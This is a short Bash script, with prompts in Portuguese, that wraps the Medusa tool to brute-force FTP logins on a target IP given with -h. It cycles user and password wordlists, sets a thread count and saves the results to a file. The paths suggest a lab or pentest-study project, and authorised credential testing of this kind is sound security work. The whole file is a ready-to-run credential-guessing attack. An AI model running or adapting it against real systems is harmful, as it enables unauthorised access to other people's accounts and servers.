#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Uso: $0 -h <ip-alvo> [-u <arquivo-usuarios>] [-p <arquivo-senhas>] [-o <arquivo-saida>] [-t <threads>]"
}

TARGET=""
USERS="wordlists/users.txt"
PASSWORDS="wordlists/passwords.txt"
OUTPUT="docs/resultados-ftp.txt"
THREADS="2"

while getopts ":h:u:p:o:t:" opt; do
  case "$opt" in
    h) TARGET="$OPTARG" ;;
    u) USERS="$OPTARG" ;;
    p) PASSWORDS="$OPTARG" ;;
    o) OUTPUT="$OPTARG" ;;
    t) THREADS="$OPTARG" ;;
    *) usage; exit 1 ;;
  esac
done

if [[ -z "$TARGET" ]]; then
  usage
  exit 1
fi

command -v medusa >/dev/null || { echo "Medusa não encontrado."; exit 127; }
mkdir -p "$(dirname "$OUTPUT")"

medusa -h "$TARGET" -U "$USERS" -P "$PASSWORDS" -M ftp -t "$THREADS" -T 2 -O "$OUTPUT"
